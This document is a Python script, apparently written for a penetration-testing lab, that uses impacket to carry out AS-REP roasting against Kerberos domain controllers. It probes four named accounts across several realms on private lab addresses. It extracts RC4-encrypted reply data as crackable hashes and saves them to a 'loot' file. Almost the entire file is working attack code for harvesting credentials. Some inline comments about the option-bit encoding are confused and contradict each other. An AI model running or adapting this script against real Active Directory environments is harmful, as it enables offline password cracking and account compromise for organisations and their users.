#!/usr/bin/env python3
"""AS-REP probe with correct kdc-options encoding (BitString via pyasn1)."""
import os, sys, struct, datetime
from impacket.krb5 import constants
from impacket.krb5.types import Principal, KerberosTime
from impacket.krb5.asn1 import AS_REQ, AS_REP, KRB_ERROR, seq_set
from pyasn1.codec.der import encoder, decoder
from pyasn1.type.univ import BitString
import socket

PROBES = [
    ('brandon.stark', 'NORTH.SEVENKINGDOMS.LOCAL', '192.168.56.11'),
    ('missandei',     'ESSOS.LOCAL',              '192.168.56.12'),
    ('Administrator', 'NORTH.SEVENKINGDOMS.LOCAL', '192.168.56.11'),
    ('vagrant',       'SEVENKINGDOMS.LOCAL',      '192.168.56.10'),
]

def kdc_xact(dc_ip, data, port=88, timeout=8):
    s = socket.socket(); s.settimeout(timeout); s.connect((dc_ip, port))
    s.sendall(struct.pack('>I', len(data)) + data)
    hdr = b''
    while len(hdr) < 4:
        chunk = s.recv(4 - len(hdr))
        if not chunk: break
        hdr += chunk
    if len(hdr) < 4:
        s.close(); return None
    ln = struct.unpack('>I', hdr)[0]
    buf = b''
    while len(buf) < ln:
        chunk = s.recv(ln - len(buf))
        if not chunk: break
        buf += chunk
    s.close()
    return buf

def build_asreq(user, realm):
    asreq = AS_REQ()
    asreq['pvno'] = 5
    asreq['msg-type'] = 10
    body = asreq['req-body']
    # kdc-options BitString: forwardable(1) + renewable(8) + renewable-ok(9) = 0x40010140... 
    # Simplest: encode KDCOptions bitset manually
    # bit 1 (forwardable) = 1, bit 8 (renewable) = 1, bit 9 (renewable-ok) = 1
    # BitString encoded as (value, length-in-bits)
    # bits 0..31 little-endian: bit 1 -> 0x02, bit 8 -> 0x100, bit 9 -> 0x200
    # => 0x00000302 with bit-length=32
    # But typically AS-REP needs canonical-check (15) etc; simplest is to use empty options
    bs = BitString(value=(0x40, 8, 0))  # forwardable only (bit 1, 0-indexed)
    body['kdc-options'] = bs
    body['cname'] = Principal(user, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    body['realm'] = realm
    body['sname'] = Principal('krbtgt', realm, type=constants.PrincipalNameType.NT_SRV_INST.value)
    body['till'] = KerberosTime.asn1(datetime.datetime.utcnow() + datetime.timedelta(days=1))
    body['rtime'] = KerberosTime.asn1(datetime.datetime.utcnow() + datetime.timedelta(days=1))
    body['nonce'] = struct.unpack('Q', os.urandom(8))[0]
    seq_set(body, 'etype', [23, 17, 18])
    return encoder.encode(asreq)

for user, realm, dc in PROBES:
    print(f'\n=== {user}@{realm} @ {dc} ===', flush=True)
    try:
        blob = build_asreq(user, realm)
        resp = kdc_xact(dc, blob)
        if resp is None:
            print('  no response', flush=True)
            continue
        # try AS-REP
        try:
            asrep, _ = decoder.decode(resp, asn1Spec=AS_REP())
            cname = str(asrep['cname']) if 'cname' in asrep else '?'
            crealm = str(asrep['crealm']) if 'crealm' in asrep else '?'
            etype = int(asrep['enc-part']['etype'])
            cipher = bytes(asrep['enc-part']['cipher'])
            print(f'  AS-REP cname={cname} crealm={crealm} etype={etype} cipher_len={len(cipher)}', flush=True)
            if etype == 23 and len(cipher) > 0:
                line = f'$krb5asrep$23${cname}@{crealm}:{cipher.hex()}\n'
                print(f'  >>> HASH: {line.strip()}', flush=True)
                with open('/tmp/loot/asrep_probes.txt', 'a') as f:
                    f.write(line)
        except Exception:
            pass
        # try KRB-ERROR
        try:
            err, _ = decoder.decode(resp, asn1Spec=KRB_ERROR())
            ecode = int(err['error-code'])
            etext = str(err['e-text']) if 'e-text' in err and err['e-text'] is not None else ''
            edata = bytes(err['e-data']) if 'e-data' in err and err['e-data'] is not None else b''
            print(f'  KRB-ERROR code={ecode} text={etext!r} edata_hex={edata.hex()[:80] if edata else ""}', flush=True)
        except Exception:
            print(f'  RAW hex first 80: {resp[:80].hex()}', flush=True)
    except Exception as e:
        print(f'  ERR: {type(e).__name__}: {e}', flush=True)
